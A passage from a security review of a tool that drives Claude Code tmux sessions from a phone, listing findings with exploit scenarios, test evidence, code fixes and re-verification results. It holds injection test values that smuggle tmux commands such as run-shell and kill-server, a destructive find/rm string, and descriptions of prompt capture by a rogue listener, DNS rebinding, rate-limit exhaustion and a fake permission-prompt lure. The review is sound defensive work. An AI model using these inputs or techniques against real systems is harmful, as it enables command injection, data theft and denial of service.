  - [hooks/claudetrol-hook.sh:26-41](../hooks/claudetrol-hook.sh#L26-L41)
  - [server/src/index.ts:94-102](../server/src/index.ts#L94-L102): shutdown never removes `runtime.json`
  - [server/src/config.ts:39-41](../server/src/config.ts#L39-L41)

**Problem.** Once hooks are installed, every Claude event in every tmux pane POSTs the complete hook JSON, together with an `x-claudetrol-secret` header, to `127.0.0.1:$PORT`. For UserPromptSubmit, that JSON includes the full prompt text, `transcript_path` and `cwd`. `$PORT` is read from `runtime.json`, or is 7777 when that file is missing.

Nothing checks that Claudetrol is actually running:
- `runtime.json` outlives the server (test K).
- The 7777 fallback applies even if Claudetrol has never run.

Hooks fire all day, while Claudetrol is off most of the time, so this situation is the norm. The server reads only `hook_event_name`, `session_id` and `message` ([hooks.ts:52-66](../server/src/hooks.ts#L52-L66)).

**Exploit scenario.** While Claudetrol is stopped, any process bound to `127.0.0.1:<that port>` receives every prompt the user types into Claude, plus the hook secret. Prompts often contain pasted keys, credentials and proprietary code.

This matters for listeners that couldn't otherwise read `~/.claude`:
- another macOS user (loopback ports are shared across accounts);
- a Docker container with a published port;
- a sandboxed app;
- an unrelated dev server that logs request bodies.

7777 is also a common default port for other software, such as game servers. Anyone who holds the secret and can reach the loopback port can also forge hook events, and so put fake notification text on the phone.

**Evidence.** Test L: running `TMUX_PANE=%3 sh hooks/claudetrol-hook.sh` with a temporary HOME and config dir delivered the prompt, the transcript path, the cwd and the secret to a rogue listener.

**Minimal fix.**

1. Remove `runtime.json` on shutdown if it still records our pid:

   ```ts
   // config.ts
   export function removeRuntimeInfo(pid: number): void {
     const file = join(configDir(), 'runtime.json');
     try {
       if ((JSON.parse(readFileSync(file, 'utf8')) as RuntimeInfo).pid === pid) unlinkSync(file);
     } catch { /* missing or unreadable */ }
   }
   // index.ts: call removeRuntimeInfo(process.pid) at the top of shutdown() and from process.on('exit')
   ```

2. In the hook, drop the 7777 fallback, and send nothing unless the recorded server is alive:

   ```sh
   [ -r "$DIR/runtime.json" ] || exit 0
   PORT=$(sed -n 's/.*"port"[[:space:]]*:[[:space:]]*\([0-9][0-9]*\).*/\1/p' "$DIR/runtime.json" 2>/dev/null | head -n 1)
   pid=$(sed -n 's/.*"pid"[[:space:]]*:[[:space:]]*\([0-9][0-9]*\).*/\1/p' "$DIR/runtime.json" 2>/dev/null | head -n 1)
   [ -n "$PORT" ] && [ -n "$pid" ] && kill -0 "$pid" 2>/dev/null || exit 0
   ```

**Better fix.** Serve `/api/hook` on a Unix socket in the 0700 config dir (`curl --unix-socket "$DIR/hook.sock" http://localhost/api/hook`) and remove it from the TCP server. This has three benefits:
- only this user can connect to the socket, or claim it;
- the endpoint is no longer on the port cloudflared forwards;
- the header heuristic at [http.ts:219](../server/src/http.ts#L219) stops mattering.

Also stop sending fields the server never reads, for example with `jq -c '{hook_event_name, session_id, message}'` (`/usr/bin/jq` is present on this Mac).

**Re-verification (2026-12-05): Fixed**, with the better fix.
- The hook only talks to a Unix socket in the 0700 config dir, `hook-<tmux server>.sock` (mode 0600), and passes the secret through `-K /dev/fd/3` ([claudetrol-hook.sh:42-50](../hooks/claudetrol-hook.sh#L42-L50)). Over TCP, `/api/hook` is 404, even with the secret (G-tcp).
- L1: with the server stopped and a rogue listener on its port, six hook variants each exited 0, and the listener got nothing. It used to get the prompt and the secret.
- K and K′: SIGINT and SIGTERM remove `runtime.json` and the socket. L2: with the server running, hook events still arrive.
- Leftovers, in [F21](#f21--smaller-items-from-the-re-verification): the hook still forwards the whole body, though only to the user's own socket, and SIGHUP skips the cleanup. Round 2 fixed SIGHUP; trimming the body is deferred (§7.1).

### F4 — Unauthenticated requests can exhaust the CPU (rate-limiter prune, cookie hashing)

- **Severity:** Low. This is the most serious remote finding, but it only affects availability.
- **Where:**
  - Rate limiter: [server/src/auth.ts:9](../server/src/auth.ts#L9), [:43-56](../server/src/auth.ts#L43-L56), [:86-92](../server/src/auth.ts#L86-L92).
  - How the key is chosen: [:76-80](../server/src/auth.ts#L76-L80).
  - Cookie hashing: [:64-69](../server/src/auth.ts#L64-L69).

**Problem.**
1. `failures` is an unbounded `Map` keyed by the raw client-IP string. Once it holds more than 1,000 keys, every `recordFailure()` calls `pruneAll()`, which copies the key list and filters every entry. So each failed `/auth` costs O(n), and a sustained attack costs O(n²). Entries last 60 s, so at r failed requests/s, each from a fresh key, the map holds about 60·r entries.
2. `isAuthed()` hashes every `ct_auth` value in the Cookie header twice (SHA-256), and bad cookies are never rate-limited (C1–C3).

**Exploit scenario.**
- **Rate limiter.** Through the tunnel, the key is `cf-connecting-ip`. Cloudflare overwrites that header, so it can't be forged, but an attacker with an IPv6 /64 (any VPS) has 2^64 source addresses, and each one is a new key. Cloudflare serves proxied hostnames over IPv6 by default; a pool of IPv4 proxies works too. At about 650 failed requests/s sustained for a minute, the map holds about 39k entries and each failure costs about 1.6 ms (§3.3), which saturates Node's single thread. Screen polling stops, WebSocket traffic stalls, and the phone has no control until the attack ends.
- **Cookie hashing.** From a single IP, requests to `/api/session` or upgrades to `/ws` carrying a 16 KB header of ~1,600 `ct_auth=x` values cost about 1 ms each. Roughly 1,000 such requests/s saturate the server, and none of them count toward the rate limit.

The token itself stays safe: brute-forcing 256 bits is infeasible at any rate. Whether Cloudflare's edge throttles these attacks first is outside the app's control. Locally, or with a non-loopback `--host`, any peer can set `cf-connecting-ip` to any value, up to about 16 KB per key, and so mint keys without needing IPv6.

**Evidence.** The benchmarks in §3.3, plus test A1: rotating `cf-connecting-ip` never reached 429.

**Minimal fix.** Use a bounded fixed-window counter, pruned on a timer rather than on every request:

```ts
const MAX_KEYS = 10_000;
const OVERFLOW = '\0overflow';                 // one shared bucket once the table is full
const buckets = new Map<string, { count: number; resetAt: number }>();
setInterval(() => {
  const now = Date.now();
  for (const [k, b] of buckets) if (b.resetAt <= now) buckets.delete(k);
}, windowMs).unref();
const keyFor = (ip: string) => (buckets.has(ip) || buckets.size < MAX_KEYS ? ip : OVERFLOW);
// isRateLimited(ip): const b = buckets.get(keyFor(ip)); return !!b && b.resetAt > Date.now() && b.count >= maxFailures;
// recordFailure(ip): on buckets.get(keyFor(ip)), start a new window if expired, else count++
```

Also normalize the key in `clientIp()`:
- trust `cf-connecting-ip` only when the TCP peer is loopback (that is, cloudflared), using `isLoopbackAddress`, which is in [http.ts:51](../server/src/http.ts#L51);
- cap the key at 45 characters;
- group IPv6 addresses by /64 (expand `::`, keep the first four hextets).

Cap the cookie work in `isAuthed()`. The session value's length is public, so skipping values of the wrong length leaks nothing:

```ts
for (const v of cookieValues(cookieHeader, COOKIE_NAME).slice(0, 4)) {
  if (v.length === sessionValue.length) ok = safeEqual(v, sessionValue) || ok;
}
```

Land this together with F5. F5's fix adds a second path into `recordFailure()`, and the overflow bucket is only harmless once valid credentials skip the limiter.

**Re-verification (2026-12-05): Fixed.**
- The cost per failure is flat: 0.0002–0.0005 ms from 1k to 100k keys. It was 0.254 ms at 10k and 1.212 ms at 30k. A 16 KB header of tiny `ct_auth` values costs 0.047 ms (it was 1.051 ms).
- `cf-connecting-ip` counts only from a loopback peer. IPv6 is keyed by /64 (R1), and a 4,000-character header is harmless (R2).
- A1 still gets 401 every time. That's by design: each Cloudflare client IP has its own budget. Once 10,000 keys exist, new IPs share one overflow bucket. That's harmless now that valid credentials skip the limiter (F21).

### F5 — The rate limit is checked before credentials, so anyone sharing the phone's IP can lock it out

- **Severity:** Low
- **Where:**
  - [server/src/ws.ts:247-248](../server/src/ws.ts#L247-L248)
  - [server/src/http.ts:202-206](../server/src/http.ts#L202-L206)
  - Failures are recorded only at [http.ts:211](../server/src/http.ts#L211). Bad cookies at [http.ts:182](../server/src/http.ts#L182) and [ws.ts:248](../server/src/ws.ts#L248) are never counted.

**Problem.** Once an IP is rate-limited:
- the WebSocket gate returns 429 before it even looks at a valid cookie;
- `/auth` returns 429 even for the correct token.

Meanwhile, bad-cookie attempts are never counted. So the limiter punishes legitimate users and does nothing on the cookie path.

**Exploit scenario.** The attacker knows the tunnel URL and shares the phone's public IP, for example:
- the same café or office Wi-Fi;
- a mobile carrier's shared NAT;
- the same VPN exit.

Sending about 10 bad `/auth` requests a minute keeps that IP at 429. Every WebSocket reconnect from the phone then fails (iOS closes sockets when Safari goes to the background), and so does re-scanning the QR code. The user is locked out of their sessions for as long as the attacker keeps going.

**Evidence.**
- B1/B2: from a rate-limited IP, a valid-cookie upgrade and a valid-token `/auth` both got 429.
- C1–C3: 80 bad-cookie requests were never counted.

**Minimal fix.** Check credentials first, and send only unauthenticated attempts through the limiter.

```ts
// ws.ts onUpgrade
const ip = auth.clientIp(req.headers, req.socket.remoteAddress);
if (!auth.isAuthed(req.headers.cookie)) {
  if (auth.isRateLimited(ip)) return rejectUpgrade(socket, 429);
  auth.recordFailure(ip);
  return rejectUpgrade(socket, 401);
}
if (!originAllowed(req.headers.origin, req.headers.host)) return rejectUpgrade(socket, 403);
```

```ts
// http.ts handleAuth: a valid token always wins; only failures are limited
if (auth.checkToken(token)) { /* 303 + Set-Cookie, as today */ return; }
if (auth.isRateLimited(ip)) return sendText(res, 429, 'Too many attempts. Try again in a minute.', { 'Retry-After': '60' });
auth.recordFailure(ip);
```

Checking the token before the limit is safe only because the token is 256-bit. If the token ever becomes a short code people can type, keep `/auth` rate-limited, but still let valid cookies through. Update [ws.test.ts:183-186](../server/test/ws.test.ts#L183-L186) and [http.test.ts:187-195](../server/test/http.test.ts#L187-L195).

**Re-verification (2026-12-05): Fixed.**
- B1/B2/B3, from a rate-limited IP: a valid-cookie upgrade → 101, `/api/session` → 200, and a valid token or code at `/auth` → 303. B1 and B2 used to get 429.
- C1/C2: wrong cookies now count, on `/api/session` and on `/ws` (10 × 401, then 429). C3: malformed values count too. C4: requests with no `ct_auth` get 401 and aren't counted.

### F6 — The session cookie is static, works on any host and can't be revoked

- **Severity:** Low
- **Where:** [server/src/auth.ts:42](../server/src/auth.ts#L42), [:72](../server/src/auth.ts#L72)

**Problem.** The cookie value is `HMAC-SHA256(token, 'ct-session-v1')`. That value is identical for:
- every login and every device;
- every host name: 127.0.0.1, localhost, and every trycloudflare URL;
- every server run, until `--rotate-token`.

`Max-Age` is enforced only by the browser; the server accepts the value forever. There is no logout, and no way to revoke a single device.

**Exploit scenario.**
- **Replay.** Anyone who sees the cookie once can replay it indefinitely, against loopback or against any later tunnel URL. The hostname changes on every run; the cookie doesn't.
- **Leaks to every local port.** Browsers send 127.0.0.1 and localhost cookies to every port on that host (RFC 6265 §8.5). After one "Open on this Mac" login, the cookie goes to every local server the browser visits under that name. That includes a container's published port, a dev server, or an `ssh -L` forward whose remote end logs headers. With the tunnel URL, which the threat model assumes is known, that is full remote access.
- **Lost devices.** A lost or shared phone keeps access until the token is rotated.

**Minimal fix.**
- Issue a random session id per login (`randomBytes(32)`).
- Keep `{ id → host, createdAt, lastSeen }` on the server, with an idle expiry.
- Clear all sessions on `--rotate-token`, and add `POST /api/logout`.
- Optionally, reject a session presented on a different Host than the one it was issued for.

The cheapest step is to mix a per-process random value into the HMAC, so cookies die with the server. Quick-tunnel users re-scan on every run anyway, because the hostname changes. Local and dev users would have to sign in again after each restart.

**Re-verification (2026-12-05): Fixed.**
- Each login gets 32 random bytes. The server stores only their SHA-256 digest, bound to the Host the login came in on ([auth.ts:205-211](../server/src/auth.ts#L205-L211)). Sessions end after 7 idle days, and on logout, restart and `--rotate-token`.
- R7: three logins gave three different cookies. R25: a cookie from the previous run → 401. R26: after `--rotate-token`, the old cookie and the old token → 401.
- R10: a same-origin `POST /api/logout` → 204 with a clearing `Set-Cookie`, and that session's sockets close with 4401 within 1 ms. R8: a cross-origin logout, or one with no Origin → 403.
- R12: the cookie replayed on another Host (`localhost:7790`, `127.0.0.1:7791`) → 401.
- Left over:
  - The browser keeps the cookie for 30 days, and the server has no absolute lifetime, only the sliding 7-day idle limit (F21).
  - The Host binding doesn't stop a non-browser client that sets the Host itself (F18).

### F7 — The long-lived token is put in URLs and the QR code

- **Severity:** Low
- **Where:** [server/src/index.ts:115](../server/src/index.ts#L115), [:126-129](../server/src/index.ts#L126-L129); [server/src/http.ts:205](../server/src/http.ts#L205)

**Problem.** The master token, valid until `--rotate-token`, is printed inside `…/auth?token=<64 hex>` URLs and encoded in the QR code.

**Exploit scenario.** The URL can leak in several ways:
- **Browser history.** It can end up in the phone's history and in synced history (iCloud, Chrome sync), and the address bar autocompletes it. The server's immediate 303 doesn't reliably keep it out.
- **Screens.** It shows up in screenshots and screen shares of the terminal. Anyone who points a camera at the QR code, even briefly, gets permanent access.
- **Scrollback.** It stays in terminal scrollback, including tmux history if Claudetrol runs inside tmux.

Any one of these, plus the tunnel URL, gives full access, and the token keeps working across restarts.

**Already mitigated:**
- `Referrer-Policy: no-referrer` ([http.ts:156](../server/src/http.ts#L156), [ws.ts:41](../server/src/ws.ts#L41));
- `Cache-Control: no-store` on `/auth` ([http.ts:168-170](../server/src/http.ts#L168-L170));
- the 303 redirect to `/`;
- no request logging;
- the token is never in argv.

**Minimal fix.** Put a one-time login code in the QR code and URL instead of the token. The code is random, single-use, expires after about 10 minutes, and can be regenerated on demand. `/auth` exchanges it for a session (see F6), so the long-lived token never leaves the Mac.

**Re-verification (2026-12-05): Fixed.**
- Only `/auth?code=` links are printed: 16 random bytes, single use, valid for 10 minutes, at most 4 outstanding. SIGUSR1 or Enter prints fresh ones ([index.ts:132-150](../server/src/index.ts#L132-L150)). The token appears in no output, and not in `runtime.json` (R22).
- R16: a code works once. R32: ten parallel uses of one code → exactly one 303. R17: the oldest of five codes is refused. R18: bad codes count, and a valid code still works from a limited IP.
- `/auth?token=` still works, as P3 intends.
- Regression: the stdin reader added for Enter freezes a server running as a background job ([F19](#f19--a-server-started-as-a-background-job-stops-at-the-first-keystroke)). Fixed in round 2: the server never reads its terminal.

### F8 — tmux's parser eats a trailing `;` in input (latent argument injection)

- **Severity:** Low
- **Where:** [server/src/tmux.ts:87](../server/src/tmux.ts#L87), and key names at [:92](../server/src/tmux.ts#L92). Pane ids are only length-checked at [server/src/ws.ts:86-88](../server/src/ws.ts#L86-L88).

**Problem.** tmux treats any argv element that ends in `;` as a command separator, even though `execFile` involves no shell. It also unescapes a trailing `\;` to `;`.
- `send-keys -t %0 -l -- 'ls;'` types `ls`, and a lone `;` types nothing.
- `find . -exec rm {} \;` arrives as `find . -exec rm {} ;`, which changes what the shell runs.
- In any position other than the last, the separator starts a new tmux command: `… -- 'x;' display-message -p …` ran `display-message` (H5). From there, `run-shell` executes arbitrary commands.

There is no injection today:
- `text` is always the last argv element.
- Key names are the only client data in earlier positions (and `sendKeys` at :92 doesn't use `--`), but they're checked against an allow-list twice: [ws.ts:141-143](../server/src/ws.ts#L141-L143) and [actions.ts:93-95](../server/src/actions.ts#L93-L95).
- Pane ids must name a known pane ([ws.ts:294](../server/src/ws.ts#L294)). In test H4, `%0;run-shell` → "unknown pane".

The risk is latent. Any future action that puts client text earlier in the argv, such as a session or target name, or a loosened key list, becomes tmux command injection, and through `run-shell`, shell execution.

**Evidence.** H1, H4, H5 and H8.

**Minimal fix.**

```ts
// tmux.ts sendLiteral
const arg = text.endsWith(';') ? `${text.slice(0, -1)}\\;` : text;
await run(['send-keys', '-t', pane, '-l', '--', arg]);
```

On the isolated server (H8), `x;`, `;`, `a\;`, `find . -exec rm {} \;` and `no-semicolon` all arrived unchanged with this escape. Also:
- make `isPaneId` strict, `/^%\d{1,10}$/`, as [hooks.ts:10](../server/src/hooks.ts#L10) already does;
- add a test that no `KEYS` entry starts with `-` or ends with `;`.

**Re-verification (2026-12-05): Fixed.**
- H1/H8: `ls;`, `;`, `a\;`, `find . -exec rm {} \;` and `x; display-message -p INJECTED;` reached the byte logger unchanged.
- H4: the pane `%0;run-shell`, the keys `-t` and `Enter;`, and a subscribe to `%0;kill-server` are refused. Pane ids must be `%N` ([tmux.ts:18](../server/src/tmux.ts#L18), [ws.ts:37](../server/src/ws.ts#L37)).
- H5, through the app: the text arrived literally, and tmux ran no second command.

### F9 — Control characters and multi-line input are typed unfiltered

- **Severity:** Low
- **Where:** [server/src/actions.ts:78-89](../server/src/actions.ts#L78-L89). Only `\r` is normalized, at [:81](../server/src/actions.ts#L81).

**Problem.** `input.text` can contain any control character (C0 or C1) or escape sequence, and they are all typed verbatim. Line editors treat control characters as commands:
- **Ctrl-O** runs the line even with `submit:false` (zsh's accept-line-and-down-history; bash binds the same key to operate-and-get-next).
- **`\x03`, `\x04`, `\x1a`** send an interrupt, EOF and a suspend.
- **ESC sequences** drive vi, readline and Claude's TUI.

Multi-line text goes through `paste-buffer -p`. That only brackets the paste when the app has turned bracketed paste on, and macOS `/bin/bash` 3.2 doesn't, so the first line runs immediately.

**Exploit scenario.** The user copies a "command" from a web page or chat into the phone composer, intending to look it over, and inserts it without submitting. A hidden `\x0f` or a trailing newline runs it anyway; this is known as pastejacking. The sender is already authenticated, so this is a safety problem, not an auth bypass: `submit:false` does not mean "won't run".

**Evidence.**
- H2: control characters and escape sequences arrived byte for byte.
- H3: Ctrl-O ran a line in zsh with `submit:false`.
- H7: a two-line paste into bash 3.2 ran the first line.
- H6: tmux 3.7 neutralizes an embedded `ESC[201~`, so a paste can't break out of bracketed mode in apps that use it.

**Minimal fix.** After the `\r` normalization, strip every control character except tab and newline:

```ts
const normalized = text.replace(/\r\n?/g, '\n').replace(/[\x00-\x08\x0b-\x1f\x7f-\x9f]/g, '');
```

Optionally, have the composer warn before sending multi-line text to a shell pane.

This changes the documented contract ([docs/PROTOCOL.md:54](PROTOCOL.md#L54) says "typed exactly as given"). The owning groups should first add it under "Proposed changes" ([PROTOCOL.md:86](PROTOCOL.md#L86)). This review didn't edit that file.

**Re-verification (2026-12-05): Fixed** (P1).
- H2: `MARK\x0f\x1b[201~\x03\x04END` now arrives as `MARK[201~END`. C0 except tab and newline, DEL and C1 are dropped, and CR and CRLF become newlines ([actions.ts:18-28](../server/src/actions.ts#L18-L28)).
- H3: Ctrl-O with `submit:false` no longer runs the line.
- H7 remains, and P1 accepts it: bash 3.2 without bracketed paste still runs each line of a multi-line paste.
- The composer now warns inline before multi-line text goes to any pane that isn't Claude, and needs a second Send ([Composer.tsx:134-151](../web/src/controls/Composer.tsx#L134-L151)). It also says how many control characters the server will drop (W16, W17). The reviewer wrote that client code (see Independence). Round 2 reviewed it independently (§3.6): the confirm never sends the input twice, but see F22 and F24.

### F10 — No Host allow-list, so DNS rebinding reaches the unauthenticated endpoints

- **Severity:** Low
- **Where:** [server/src/http.ts:154-198](../server/src/http.ts#L154-L198); [server/src/ws.ts:233-251](../server/src/ws.ts#L233-L251)

**Problem.** The server answers requests with any Host header. In test F, `Host: rebind.attacker.example:47791` got 200 from both `/healthz` and `/`. With DNS rebinding, a page on the attacker's domain ends up same-origin with the local server.

**Exploit scenario.** A rebinding page in the Mac's browser can't use the WebSocket or `/api/session`. The cookie is tied to its host, so a same-origin upgrade arrives with no cookie and gets 401 (test F). It can still:
- read the static app;
- call `/api/hook`, where only the secret stops it (in test G, a valid secret with a rebinding Host got 204);
- send `/auth` requests with a forged `cf-connecting-ip`. That's an ordinary header for a same-origin `fetch`, so the page can mint rate-limiter keys (F4) or lock out a chosen client IP, such as the phone's public IP (F5).

Chrome's Local Network Access checks block or prompt for this, but other browsers may not.

**Minimal fix.** At the top of `handle()` and of `onUpgrade`, return 421 unless the Host is one of:
- a loopback name, on any port;
- the `--host` value;
- with `--tunnel`, the tunnel host (or `*.trycloudflare.com`).

Accept `/api/hook` only with `Host: 127.0.0.1:<port>`, which is what the hook sends.

```ts
const hostname = (h?: string) => { try { return new URL(`http://${h}`).hostname.toLowerCase(); } catch { return ''; } };
const hostAllowed = (h?: string) => {
  const n = hostname(h);
  return ['127.0.0.1', 'localhost', '[::1]', bindHost].includes(n) || (tunnelOn && n.endsWith('.trycloudflare.com'));
};
```

**Re-verification (2026-12-05): Fixed.**
- F: Host `rebind.attacker.example:7790` → 421 on every route, including `/healthz`, `/`, `/auth` with a valid token (no cookie is set) and the upgrade. These used to answer 200.
- R3: loopback names are allowed in any spelling the URL parser normalizes (`127.1`, `[::1]`, `LOCALHOST`). `localhost.`, `127.0.0.2` and `[::ffff:127.0.0.1]` are refused.
- R4: 14 Hosts crafted to inject into the CSP → 421. R5: with duplicate Host headers, the first one decides. R15: no Host → 421 (HTTP/1.0) or 400.
- Code: [hosts.ts](../server/src/hosts.ts), checked first in [http.ts:215-218](../server/src/http.ts#L215-L218) and [ws.ts:270](../server/src/ws.ts#L270).

### F11 — Installer: non-atomic write, lost-update race, silent replacement

- **Severity:** Low
- **Where:**
  - [scripts/install-hooks.ts:160](../scripts/install-hooks.ts#L160), the write that follows the read at [:110](../scripts/install-hooks.ts#L110)
  - [:152-158](../scripts/install-hooks.ts#L152-L158)
  - [:52](../scripts/install-hooks.ts#L52)
  - [:16](../scripts/install-hooks.ts#L16)

**Problems and exploit scenarios.**
- **Non-atomic write.** `writeFileSync(settingsPath, json)` truncates the file and rewrites it in place. A crash or a full disk mid-write leaves a truncated `settings.json`. The backup helps only if the user notices.
- **Lost update.** Any other writer between the read at :110 and the write at :160, such as Claude Code or a dotfile sync, loses its change.
- **Loose permissions.** A newly created `settings.json` gets the umask default, usually 0644, even though that file often ends up holding API keys in `env`.
- **Silent replacement.** A `hooks[event]` value that isn't an array is silently replaced (:52) instead of refused.
- **Over-broad match.** `isOurs` matches any command that merely contains `claudetrol-hook.sh` (:16), so uninstalling can remove a user's own wrapper hook.
- **Backups pile up.** Backups keep the original file mode (verified), but accumulate next to `settings.json` (:152-155).

**Minimal fix.** Write a temporary file next to the real target, keep the target's mode, check that the file didn't change, then rename. Writing through `realpathSync` also keeps dotfile symlinks intact, which is the stated reason for writing in place today (:159).

```ts
const real = exists ? realpathSync(settingsPath) : settingsPath;
const tmp = `${real}.claudetrol-tmp-${process.pid}`;
writeFileSync(tmp, json, { flag: 'wx', mode: exists ? statSync(real).mode & 0o777 : 0o600 });
if (exists && readFileSync(real, 'utf8') !== text) {   // `text` is the content read at :110
  unlinkSync(tmp);
  error(`${settingsPath} changed during install; nothing was written. Re-run.`);
  return 1;
}
renameSync(tmp, real);
```

Also refuse a `hooks[event]` that isn't an array, and have `isOurs` match the exact installed command.

**Re-verification (2026-12-05): Fixed.** I2–I11:
- re-runs change nothing;
- other hooks and keys are kept;
- a symlinked `settings.json` stays a symlink;
- modes are kept, and a new file gets 0600;
- a non-array `hooks.Stop`, an array `hooks` or invalid JSON → exit 1, with nothing written;
- a user's own wrapper hook is left alone;
- backups are pruned to 5;
- no temporary files are left behind.

Two cosmetic leftovers are in [F21](#f21--smaller-items-from-the-re-verification): a read-only `settings.json` gives a stack trace after the backup and copy were made, and `--dry-run` creates the config dir. Round 2 fixed both.

### F12 — No Content-Security-Policy, and in this app an XSS means code execution

- **Severity:** Info
- **Where:**
  - [server/src/http.ts:154-157](../server/src/http.ts#L154-L157): security headers are set, but no CSP.
  - [web/src/views/TerminalView.tsx:18](../web/src/views/TerminalView.tsx#L18), [:70](../web/src/views/TerminalView.tsx#L70): `dangerouslySetInnerHTML`.

**Problem.** Terminal output is rendered as HTML, and attackers can influence that output: any program's output, a file someone `cat`s, Claude summarizing a web page. ansi_up is configured safely today ([web/src/lib/ansi.ts:63-64](../web/src/lib/ansi.ts#L63-L64), `escape_html = true`), and I found no XSS.

Any future regression, though, would let terminal content run script in the signed-in page, and that script can drive the WebSocket. In this app, XSS equals code execution.

**Minimal fix.** Send this header with HTML responses from the Node server. The Vite dev server isn't affected.

```
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; connect-src 'self'; object-src 'none'; base-uri 'none'; form-action 'none'; frame-ancestors 'none'
```

`style-src` needs `'unsafe-inline'` for three things: the inline `<style>` in `index.html`, the one in `htmlPage()`, and ansi_up's style attributes. Check on the phone that `connect-src 'self'` allows the same-origin `wss:` connection; older Safari versions need it listed explicitly.

**Re-verification (2026-12-05): Fixed.**
- The CSP, `nosniff`, `no-referrer` and `X-Frame-Options: DENY` are on every page, asset, API and error response ([http.ts:209-219](../server/src/http.ts#L209-L219)). Plain-text rejections (421, and upgrade 401, 403 and 429) carry the other three headers.
- `connect-src` also lists `ws://` and `wss://` for the request's own normalized Host, which covers older Safari.
- The built app runs under it with no violations: W4, W12, and W18 after B-front's changes.

### F13 — Miscellaneous hardening

- **Severity:** Info

**File and directory modes:**
- [config.ts:40](../server/src/config.ts#L40): `mode: 0o600` only applies when `runtime.json` is first created. Chmod after writing, because the `tunnelUrl` in that file is half of what the attacker needs.
- [config.ts:10](../server/src/config.ts#L10): an existing config dir is never set back to 0700, and F2's fix relies on it being private.
- [config.ts:22-23](../server/src/config.ts#L22-L23): when an invalid secret file is rewritten, it keeps the old file's mode until the `chmodSync` on the next line. Write to a temporary file and rename it instead.

**Other:**
- **Hook body read before the secret check.** `/api/hook` reads up to 2 MiB of body before it checks the secret ([http.ts:224-229](../server/src/http.ts#L224-L229)). Check `x-claudetrol-secret` first. Only local clients can reach this endpoint.
- **Non-loopback `--host`.** [index.ts:73-78](../server/src/index.ts#L73-L78) prints a warning. Plain HTTP on the LAN exposes the token and cookie to anyone sniffing, and LAN peers can forge `cf-connecting-ip` (F4). Consider requiring an explicit flag such as `--insecure-lan`.
- **Unbounded growth by authenticated clients.**
  - The per-pane action queues have no depth limit ([actions.ts:25-34](../server/src/actions.ts#L25-L34)), so a client can queue thousands of 5000-line `history` requests ([ws.ts:310-315](../server/src/ws.ts#L310-L315)).
  - `send()` ignores `bufferedAmount` for acks and history responses ([ws.ts:197-202](../server/src/ws.ts#L197-L202)).

  Cap the queue depth, and close clients that go past a hard buffer limit.
- **Input in argv.** Single-line input, including anything typed at a password prompt, briefly appears in the argv of a short-lived `tmux send-keys` process ([tmux.ts:87](../server/src/tmux.ts#L87)). Multi-line input goes through stdin instead. The risk is low on a single-user Mac.

**Re-verification (2026-12-05): Fixed.**
- R23: an existing 0755 config dir and 0644 secret files become 0700 and 0600 at startup. `runtime.json`, the hook socket and the installed hook are 0600, 0600 and 0500.
- G-socket: a wrong secret with a 3 MiB body → 403 in 1 ms, so the body isn't read.
- R6: each pane's queue is capped at 32 (40 queued history requests → 32 ok, 8 `busy`). J: a 1.5 MiB frame → 1009. R36: a client that stops reading is dropped once 16 MiB are buffered.
- Unchanged, and acceptable: a non-loopback `--host` still only warns, and single-line input still passes through tmux's argv.
- Side effect: a single history reply over 16 MiB trips the same drop for a client that is reading normally ([F20](#f20--one-history-reply-over-16-mib-drops-a-client-that-is-reading-normally)). Fixed in round 2: replies are trimmed to 8 MiB, and only the backlog counts.

### F14 — `?mock=1` works in the production build, so a crafted link shows fake panes and fake permission prompts

- **Severity:** Low
- **Where:** [web/src/main.tsx:40-47](../web/src/main.tsx#L40-L47). The only marker is the thin strip at [web/src/controls/ConnectionBanner.tsx:110-113](../web/src/controls/ConnectionBanner.tsx#L110-L113).

**Problem.** `boot()` loads `./mock` whenever the query string has `mock=1`, with no `import.meta.env.DEV` guard. So Vite ships the mock as a lazy chunk (`dist/assets/mock-BsNKKAHj.js`, 45 kB), and the Node server serves it like every static file, without auth.

In mock mode the app never contacts the server. All of these are simulated in the page:
- the session check and the socket;
- the panes;
- Claude's states and its permission dialogs.

The only sign is a one-line "MOCK" strip, marked `aria-hidden`.

**Exploit scenario.** Someone who knows the tunnel URL sends the user `https://<tunnel>/?mock=1#/p/%250` with "Claude is asking for permission, check your panel". The link is on the real origin, so it looks and behaves like the user's own panel:
- four plausible panes in a "connected" state;
- Claude working;
- a permission dialog that opens by itself.

The user answers it ("1. Yes", or a typed instruction) and believes the real prompt is handled. Nothing reaches the Mac. The real session stays blocked, or a prompt the user meant to refuse is still waiting.

The attacker can't choose what the mock shows: it reads no other parameters, and its text is fixed in the bundle (`mock/content.ts`). Nothing typed leaves the browser. So the harm is limited to deception and denial of service.

**Evidence.**
- W1: a fresh production build contains `mock-BsNKKAHj.js`, exactly like `web/dist`.
- W9: `?mock=1` on the built app showed the full mock, including the permission dialog and the composer, under the production CSP. The only marker was the MOCK strip. A-harden saw the same on its own server (:7782).
- W10: with the fix below, the build has no mock chunk.

**Minimal fix.**

```diff
-  if (new URLSearchParams(location.search).get('mock') === '1') {
+  if (import.meta.env.DEV && new URLSearchParams(location.search).get('mock') === '1') {
```

Vite replaces `import.meta.env.DEV` with `false` in production builds, so the branch and the chunk disappear. If a production demo mode is ever wanted:
- put it behind a build flag such as `VITE_ENABLE_MOCK=1`;
- replace the strip with a visible banner such as "Demo data: not connected to your Mac".

B-front's new mock parameters (`signedOut=1`, `limited=1`) would then exist only in dev as well.

**Re-verification (2026-12-05): Open.** The one-line fix is requested on the board but not applied. [main.tsx:40](../web/src/main.tsx#L40) still has no `import.meta.env.DEV` check, and the production build still ships the mock chunk. B-front's `signedOut=1` and `limited=1` flags sit behind the same gate, so production has them too. They only change what the mock shows.

**Re-verification (2026-12-05, round 2): Fixed.**
- The mock loads only under `import.meta.env.DEV` ([main.tsx:42](../web/src/main.tsx#L42)). So `signedOut=1`, `limited=1` and `__ctMock` exist only on the dev server too.
- V1: the build has no mock chunk, and none of the mock's code. V2: on the built app, `?mock=1` and both flags do nothing.

### F15 — OSC 8 links in terminal output become live links with spoofable text, and links with other schemes hide their text

- **Severity:** Low
- **Where:**
  - [web/src/lib/ansi.ts:82-89](../web/src/lib/ansi.ts#L82-L89): ansi_up runs with its default `url_allowlist`, which is http and https.
  - Rendered by [web/src/views/TerminalView.tsx:16](../web/src/views/TerminalView.tsx#L16) and [:64](../web/src/views/TerminalView.tsx#L64).
  - ansi_up's `process_hyperlink`: `node_modules/ansi_up/ansi_up.js:409-417`.

